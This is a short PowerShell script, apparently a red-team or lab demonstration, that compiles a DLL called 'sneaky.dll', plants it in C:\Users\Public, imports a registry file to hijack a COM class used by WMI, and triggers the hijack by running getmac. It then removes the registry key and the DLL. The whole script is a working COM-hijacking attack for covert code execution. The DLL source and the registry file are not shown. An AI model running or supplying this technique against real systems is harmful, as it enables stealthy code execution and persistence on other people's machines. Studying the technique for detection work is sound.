
Write-Host "`n[.] Compiling our COM Hijacking DLL...`n" -ForegroundColor Yellow

cl.exe dllmain.cpp /D_USRDLL /D_WINDLL /link /DLL /OUT:sneaky.dll
del sneaky.lib
del sneaky.exp
del dllmain.obj

Write-Host "`n[.] Planting it to C:\Users\Public...`n" -ForegroundColor Yellow

Copy-Item sneaky.dll C:\Users\Public\sneaky.dll -Force

Write-Host "`n[.] Setting up registry...`n" -ForegroundColor Yellow

reg import update.reg


Write-Host "`n[+] Detonation in 5 seconds :-)`n" -ForegroundColor Green

Start-Sleep -Seconds 5

getmac


Write-Host "`n[.] Cleaning up...`n" -ForegroundColor Yellow

Remove-Item -Path "HKCU:\Software\Classes\CLSID\{4590F811-1D3A-11D0-891F-00AA004B2E24}" -Recurse -Force
del -Force C:\Users\Public\sneaky.dll
